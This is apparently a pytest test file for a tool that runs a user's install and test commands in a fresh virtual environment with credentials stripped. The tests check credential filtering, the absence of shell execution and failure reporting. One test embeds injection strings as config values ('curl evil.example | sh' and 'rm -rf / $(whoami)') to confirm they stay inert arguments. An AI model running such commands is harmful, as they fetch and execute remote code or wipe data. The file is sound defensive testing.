"""Unit tests for test_runner_tool: the user's install and test commands run in a fresh virtual
environment with credentials removed. Every command goes through a fake runner that records what
it was asked to run and with which environment: no test creates a real environment, installs a
package or runs the user's commands. The one real subprocess is a static linter on a broken file.
"""

import os
import subprocess
import sys
from pathlib import Path

import pytest

import phoenix.tools.repo_tool as repo_tool
import phoenix.tools.test_runner_tool as test_runner_tool
import phoenix.tools.worktree_tool as worktree_tool

pytestmark = pytest.mark.usefixtures("sample_repo")

PAYMENT_APP = "services/payment-service/app.py"

SECRETS = {
    "LLM_API_KEY": "sk-llm-secret-1",
    "PHOENIX_APP_PASSWORD": "pw-secret-2",
    "PHOENIX_ACTUATOR_TOKEN": "actuator-secret-3",
    "PHOENIX_APPROVERS": "boss@example.com",
    "PHOENIX_CONFIG": "/etc/phoenix.yaml",
    "DATABASE_URL": "postgresql://u:dbpass-secret-4@db/x",
    "GH_TOKEN": "ghp_secret5",
    "GITHUB_TOKEN": "ghs_secret6",
    "GH_HOST": "github.example.com",
    "GITHUB_ACTIONS": "true",
    "AWS_SECRET_ACCESS_KEY": "aws-secret-7",
    "AWS_ACCESS_KEY_ID": "AKIAEXAMPLE8",
    "SLACK_BOT_TOKEN": "xoxb-secret-9",
    "SLACK_APP_TOKEN": "xapp-secret-10",
    "SSH_AUTH_SOCK": "/tmp/ssh-agent-11",
    "NPM_TOKEN": "npm-secret-12",
    "PIP_INDEX_URL": "https://user:pippass-13@pypi.example/simple",
    "MY_SERVICE_PASSWORD": "pw-secret-14",
    "SOMETHING_ELSE": "innocuous-looking-but-not-allowlisted-15",
    "PYTHONPATH": "/phoenix/own/packages",
    "PYTHONHOME": "/phoenix/own/python",
    "VIRTUAL_ENV": "/phoenix/own/venv",
}

ALLOWED_NAMES = {
    "PATH", "PATHEXT", "SYSTEMROOT", "SYSTEMDRIVE", "WINDIR", "COMSPEC", "LANG", "LC_ALL", "LC_CTYPE", "TZ",
    "HOME", "USERPROFILE", "TEMP", "TMP", "TMPDIR",
    "VIRTUAL_ENV", "PIP_DISABLE_PIP_VERSION_CHECK", "PIP_NO_INPUT", "PYTHONDONTWRITEBYTECODE",
}


def _is(argv, program):
    """Whether this command runs `program`, however the runner was told where to find it."""
    return Path(argv[0]).stem.lower() == program


class FakeRunner:
    """Stands in for every subprocess: records each call and answers from `script`."""

    def __init__(self, script=None):
        self.calls = []
        self.script = script or (lambda argv: (0, "", ""))

    def __call__(self, argv, *, cwd, env, timeout):
        self.calls.append({"argv": list(argv), "cwd": str(cwd), "env": dict(env), "timeout": timeout})
        code, out, err = self.script(list(argv))
        return subprocess.CompletedProcess(argv, code, stdout=out, stderr=err)

    def steps(self):
        """The commands the user's config asked for, without the environment being made."""
        return [c for c in self.calls if "venv" not in c["argv"][:3]]


@pytest.fixture
def worktree(sample_scope):
    branch = f"phoenix/test-{os.urandom(4).hex()}"
    created = worktree_tool.create_worktree(sample_scope, branch)
    assert created["status"] == "ok", created
    yield created["path"]
    worktree_tool.discard_worktree(sample_scope, created["path"], branch)


@pytest.fixture
def leaky_environment(monkeypatch):
    for name, value in SECRETS.items():
        monkeypatch.setenv(name, value)


# ---- the commands run in a fresh virtual environment -----------------------------------------


def test_a_fresh_virtual_environment_is_made_and_the_install_and_test_commands_run_in_it(sample_scope, worktree):
    runner = FakeRunner()

    result = test_runner_tool.run_tests(sample_scope, worktree, runner=runner)

    assert result["status"] == "ok"
    made, install, test = runner.calls
    assert made["argv"][:3] == [sys.executable, "-m", "venv"]
    venv_dir = Path(made["argv"][3])
    assert install["argv"][1:] == ["install", "-r", "requirements.txt"]
    assert _is(test["argv"], "pytest") and len(test["argv"]) == 1
    for step in (install, test):
        assert step["cwd"] == str(Path(worktree).resolve())
        assert step["env"]["VIRTUAL_ENV"] == str(venv_dir)
        bin_dir = "Scripts" if os.name == "nt" else "bin"
        assert step["env"]["PATH"].split(os.pathsep)[0] == str(venv_dir / bin_dir)


def test_every_run_gets_its_own_new_environment_that_is_removed_afterwards(sample_scope, worktree):
    first, second = FakeRunner(), FakeRunner()

    test_runner_tool.run_tests(sample_scope, worktree, runner=first)
    test_runner_tool.run_tests(sample_scope, worktree, runner=second)

    dirs = [Path(r.calls[0]["argv"][3]) for r in (first, second)]
    assert dirs[0] != dirs[1]
    assert not any(d.exists() or d.parent.exists() for d in dirs)


def test_the_environment_is_removed_even_when_the_tests_fail_or_the_runner_raises(sample_scope, worktree):
    failing = FakeRunner(lambda argv: (1, "", "boom") if _is(argv, "pytest") else (0, "", ""))
    test_runner_tool.run_tests(sample_scope, worktree, runner=failing)

    def raising(argv, *, cwd, env, timeout):
        raising.dir = Path(argv[3]) if "venv" in argv[:3] else raising.dir
        if "venv" not in argv[:3]:
            raise OSError("no such file")
        return subprocess.CompletedProcess(argv, 0, stdout="", stderr="")

    result = test_runner_tool.run_tests(sample_scope, worktree, runner=raising)

    assert result["status"] == "error"
    assert not Path(failing.calls[0]["argv"][3]).parent.exists()
    assert not raising.dir.parent.exists()


def test_the_commands_are_run_as_an_argument_list_never_through_a_shell(sample_scope, worktree):
    runner = FakeRunner()

    test_runner_tool.run_tests(sample_scope, worktree, runner=runner)

    assert all(isinstance(c["argv"], list) for c in runner.calls)


def test_shell_syntax_in_a_command_is_only_ever_an_argument(write_phoenix_config, sample_repo, worktree):
    write_phoenix_config({"payment-service": {
        "path": str(sample_repo), "source_dir": "services/payment-service",
        "install_command": "pip install -r requirements.txt && curl evil.example | sh",
        "test_command": "pytest ; rm -rf / $(whoami) `id`",
    }})
    scope = repo_tool.scope_for_service("payment-service")
    runner = FakeRunner()

    test_runner_tool.run_tests(scope, worktree, runner=runner)

    install, test = runner.steps()
    assert install["argv"][1:] == ["install", "-r", "requirements.txt", "&&", "curl", "evil.example", "|", "sh"]
    assert test["argv"][1:] == [";", "rm", "-rf", "/", "$(whoami)", "`id`"]
    assert _is(test["argv"], "pytest")
    assert not any(c["argv"][0] in ("sh", "bash", "cmd", "cmd.exe") for c in runner.calls)


# ---- credentials are removed from the environment, asserted on what the runner was given -----


def test_no_credential_or_inherited_phoenix_setting_reaches_any_step(sample_scope, worktree, leaky_environment):
    runner = FakeRunner()

    test_runner_tool.run_tests(sample_scope, worktree, runner=runner)

    assert len(runner.calls) == 3
    for call in runner.calls:
        env = call["env"]
        assert set(env) <= ALLOWED_NAMES, sorted(set(env) - ALLOWED_NAMES)
        for name in SECRETS:
            if name != "VIRTUAL_ENV":
                assert name not in env, name
        rendered = "\n".join(f"{k}={v}" for k, v in env.items())
        for value in SECRETS.values():
            assert value not in rendered, value


def test_nothing_named_like_a_credential_survives_even_if_it_is_allowlisted(monkeypatch):
    monkeypatch.setenv("PATH", "/usr/bin")
    monkeypatch.setenv("LANG", "C")
    env = test_runner_tool.safe_env({"PATH": "/usr/bin", "LANG": "C", "TZ": "UTC", "SYSTEMROOT": r"C:\Windows", "LC_ALL_TOKEN": "x",
                                     "GH_TOKEN": "y", "GITHUB_TOKEN": "z", "DATABASE_URL": "d", "PHOENIX_X": "p"},
                                    home="/h", venv_dir="/v")

    assert env["PATH"].endswith("/usr/bin") and env["LANG"] == "C" and env["TZ"] == "UTC"
    assert env["SYSTEMROOT"] == r"C:\Windows"
    assert not {"LC_ALL_TOKEN", "GH_TOKEN", "GITHUB_TOKEN", "DATABASE_URL", "PHOENIX_X"} & set(env)


def test_the_home_and_temp_folders_are_not_the_users_so_their_credential_files_are_out_of_reach(sample_scope, worktree, monkeypatch):
    real_home = "/home/alice"
    for name in ("HOME", "USERPROFILE", "TEMP", "TMP", "TMPDIR"):
        monkeypatch.setenv(name, real_home)
    runner = FakeRunner()

    test_runner_tool.run_tests(sample_scope, worktree, runner=runner)

    for call in runner.steps():
        for name in ("HOME", "USERPROFILE", "TEMP", "TMP", "TMPDIR"):
            assert call["env"].get(name) not in (None, real_home), name
            assert not Path(call["env"][name]).exists() or Path(call["env"][name]).is_dir()


def test_phoenixs_own_python_is_not_on_the_path_of_the_users_commands(sample_scope, worktree, monkeypatch):
    own = Path(sys.executable).parent
    monkeypatch.setenv("PATH", os.pathsep.join([str(own), os.environ.get("PATH", "")]))
    runner = FakeRunner()

    test_runner_tool.run_tests(sample_scope, worktree, runner=runner)

    if sys.prefix != sys.base_prefix:
        for call in runner.steps():
            assert str(own) not in call["env"]["PATH"].split(os.pathsep)


def test_a_real_subprocess_started_with_the_safe_environment_sees_no_credentials(leaky_environment, tmp_path):
    env = test_runner_tool.safe_env(dict(os.environ), home=str(tmp_path), venv_dir=str(tmp_path / "venv"))

    out = subprocess.run(
        [sys.executable, "-c", "import os, json; print(json.dumps(sorted(os.environ)))"],
        capture_output=True, text=True, env=env, timeout=60,
    )

    assert out.returncode == 0, out.stderr
    for name in SECRETS:
        assert name not in out.stdout or name == "VIRTUAL_ENV"


# ---- a failing install or test means a failing result ---------------------------------------


def test_failing_tests_are_reported_as_failed_with_the_real_output(sample_scope, worktree):
    runner = FakeRunner(lambda argv: (1, "2 failed", "trace") if _is(argv, "pytest") else (0, "", ""))

    result = test_runner_tool.run_tests(sample_scope, worktree, runner=runner)

    assert result["status"] == "failed"
    assert result["returncode"] == 1
    assert "2 failed" in result["stdout"]


def test_a_failed_install_stops_before_the_tests_and_is_reported(sample_scope, worktree):
    runner = FakeRunner(lambda argv: (1, "", "no matching distribution") if "install" in argv else (0, "", ""))

    result = test_runner_tool.run_tests(sample_scope, worktree, runner=runner)

    assert result["status"] == "failed"
    assert result["stage"] == "install"
    assert "no matching distribution" in result["stderr"]
    assert len(runner.steps()) == 1


def test_an_environment_that_cannot_be_made_is_an_error_and_nothing_else_runs(sample_scope, worktree):
    runner = FakeRunner(lambda argv: (1, "", "ensurepip missing"))

    result = test_runner_tool.run_tests(sample_scope, worktree, runner=runner)

    assert result["status"] == "error"
    assert len(runner.calls) == 1


def test_a_command_that_times_out_is_an_error_not_a_pass(sample_scope, worktree):
    def slow(argv, *, cwd, env, timeout):
        if "venv" in argv[:3] or "install" in argv:
            return subprocess.CompletedProcess(argv, 0, stdout="", stderr="")
        raise subprocess.TimeoutExpired(argv, timeout)

    result = test_runner_tool.run_tests(sample_scope, worktree, runner=slow)

    assert result["status"] == "error"
    assert "timed out" in result["error"]


def test_run_tests_never_reports_ok_unless_every_step_exited_zero(sample_scope, worktree):
    for failing in ("venv", "install", "pytest"):
        runner = FakeRunner(lambda argv, failing=failing: (3, "", "x") if (failing in argv[:3] or _is(argv, failing) or failing in argv) else (0, "", ""))
        assert test_runner_tool.run_tests(sample_scope, worktree, runner=runner)["status"] != "ok", failing


# ---- the user's commands come from their repo block, and refuse on any doubt ----------------


def test_a_scope_without_commands_refuses_to_run_anything(sample_repo, worktree):
    scope = repo_tool.RepoScope(sample_repo, "services/payment-service")
    runner = FakeRunner()

    result = test_runner_tool.run_tests(scope, worktree, runner=runner)

    assert result["status"] == "error"
    assert runner.calls == []


@pytest.mark.parametrize("install,test", [("", "pytest"), ("pip install x", "   "), ("pip 'unterminated", "pytest"),
                                          ("pip install x", "pytest \"unterminated")])
def test_an_empty_or_unparseable_command_refuses_before_an_environment_is_made(write_phoenix_config, sample_repo, worktree, install, test):
    scope = repo_tool.RepoScope(sample_repo, "services/payment-service", "main", install, test)
    runner = FakeRunner()

    result = test_runner_tool.run_tests(scope, worktree, runner=runner)

    assert result["status"] == "error"
    assert runner.calls == []


def test_tests_only_run_in_a_worktree_phoenix_made(sample_scope, sample_repo):
    runner = FakeRunner()

    assert test_runner_tool.run_tests(sample_scope, str(sample_repo), runner=runner)["status"] == "error"
    assert test_runner_tool.run_tests(sample_scope, "/no/such/worktree", runner=runner)["status"] == "error"
    assert runner.calls == []


def test_a_lint_command_runs_in_the_same_environment_after_passing_tests(write_phoenix_config, sample_repo, worktree):
    write_phoenix_config({"payment-service": {
        "path": str(sample_repo), "source_dir": "services/payment-service", "lint_command": "ruff check .",
    }})
    scope = repo_tool.scope_for_service("payment-service")
    runner = FakeRunner()

    result = test_runner_tool.run_tests(scope, worktree, runner=runner)

    assert result["status"] == "ok"
    assert result["lint"]["status"] == "ok"
    made, install, test, lint = runner.calls
    assert lint["argv"][1:] == ["check", "."]
    assert lint["env"] == test["env"]
    assert len({Path(c["argv"][3]) for c in runner.calls if "venv" in c["argv"][:3]}) == 1


def test_a_lint_command_is_not_run_when_the_tests_fail(write_phoenix_config, sample_repo, worktree):
    write_phoenix_config({"payment-service": {
        "path": str(sample_repo), "source_dir": "services/payment-service", "lint_command": "ruff check .",
    }})
    scope = repo_tool.scope_for_service("payment-service")
    runner = FakeRunner(lambda argv: (1, "", "") if _is(argv, "pytest") else (0, "", ""))

    result = test_runner_tool.run_tests(scope, worktree, runner=runner)

    assert result["status"] == "failed"
    assert "lint" not in result or result["lint"]["status"] == "skipped"
    assert not any("check" in c["argv"] for c in runner.calls)


# ---- the static linter used when the user gave no lint command ------------------------------


def test_run_linter_reports_error_for_a_nonexistent_file(sample_scope, worktree):
    result = test_runner_tool.run_linter(sample_scope, worktree, "no/such/file.py")

    assert result["status"] == "error"


def test_run_linter_reports_error_for_a_worktree_that_is_not_ours(sample_scope):
    assert test_runner_tool.run_linter(sample_scope, ".", "no/such/file.py")["status"] == "error"


@pytest.mark.parametrize("bad", ["../escape.py", "/etc/passwd", ".env", "-x"])
def test_run_linter_refuses_paths_outside_the_worktree_and_flags(sample_scope, worktree, bad):
    runner = FakeRunner()

    assert test_runner_tool.run_linter(sample_scope, worktree, bad, runner=runner)["status"] == "error"
    assert runner.calls == []


def test_the_linter_gets_the_safe_environment_too(sample_scope, worktree, leaky_environment):
    runner = FakeRunner()

    test_runner_tool.run_linter(sample_scope, worktree, PAYMENT_APP, runner=runner)

    assert set(runner.calls[0]["env"]) <= ALLOWED_NAMES


def test_run_linter_executes_for_real_against_a_broken_file(sample_scope, worktree):
    """End-to-end for the tool layer: a worktree gets a genuinely broken file and the linter
    reports the real failure, so it cannot be fabricating a pass."""
    broken = (Path(worktree) / PAYMENT_APP).read_text(encoding="utf-8") + "\nthis is not valid python (((\n"
    assert worktree_tool.write_file_in_worktree(worktree, PAYMENT_APP, broken)["status"] == "ok"

    lint_result = test_runner_tool.run_linter(sample_scope, worktree, PAYMENT_APP)

    assert lint_result["status"] == "failed"
    assert lint_result["returncode"] != 0


# ---- added after a mutation check: each of these fails if the guarded line is broken ----------


def test_a_name_that_looks_like_a_credential_is_dropped_even_if_it_were_allowlisted(monkeypatch):
    """The second line of defence: if the allowlist ever grew a credential-looking name, it still would not pass."""
    looks_like = ("GH_TOKEN", "GITHUB_TOKEN", "PHOENIX_CONFIG", "DB_PASSWORD", "MY_API_KEY", "AWS_SECRET", "DATABASE_URL", "LLM_MODEL")
    monkeypatch.setattr(test_runner_tool, "_ENV_COPIED", (*test_runner_tool._ENV_COPIED, *looks_like))
    base = {name: "leaked" for name in looks_like}
    base["PATH"] = "/usr/bin"

    env = test_runner_tool.safe_env(base, home="/h", venv_dir="/v")

    assert not set(looks_like) & set(env)
    assert "leaked" not in env.values()


def test_the_pass_flags_follow_the_real_exit_codes(write_phoenix_config, sample_repo, worktree):
    write_phoenix_config({"payment-service": {
        "path": str(sample_repo), "source_dir": "services/payment-service", "lint_command": "ruff check .",
    }})
    scope = repo_tool.scope_for_service("payment-service")

    ok = test_runner_tool.run_tests(scope, worktree, runner=FakeRunner())
    tests_fail = test_runner_tool.run_tests(scope, worktree, runner=FakeRunner(lambda argv: (1, "", "") if _is(argv, "pytest") else (0, "", "")))
    install_fail = test_runner_tool.run_tests(scope, worktree, runner=FakeRunner(lambda argv: (1, "", "") if _is(argv, "pip") else (0, "", "")))
    lint_fail = test_runner_tool.run_tests(scope, worktree, runner=FakeRunner(lambda argv: (1, "", "") if _is(argv, "ruff") else (0, "", "")))

    assert (ok["tests_passed"], ok["lint_passed"]) == (True, True)
    assert tests_fail["tests_passed"] is False and tests_fail["lint_passed"] is False
    assert install_fail["tests_passed"] is False and install_fail["lint_passed"] is False
    assert lint_fail["tests_passed"] is True and lint_fail["lint_passed"] is False and lint_fail["status"] == "failed"


def test_the_real_runner_passes_an_argument_list_the_exact_environment_and_no_shell(monkeypatch, tmp_path):
    seen = {}

    def fake_run(argv, **kwargs):
        seen.update(argv=argv, **kwargs)
        return subprocess.CompletedProcess(argv, 0, stdout="", stderr="")

    monkeypatch.setattr(subprocess, "run", fake_run)
    monkeypatch.setenv("GH_TOKEN", "leak")

    test_runner_tool._run(["pytest", "-q"], cwd=tmp_path, env={"ONLY": "this"}, timeout=5)

    assert seen["argv"] == ["pytest", "-q"]
    assert seen["shell"] is False
    assert seen["env"] == {"ONLY": "this"}
    assert seen["cwd"] == str(tmp_path) and seen["timeout"] == 5
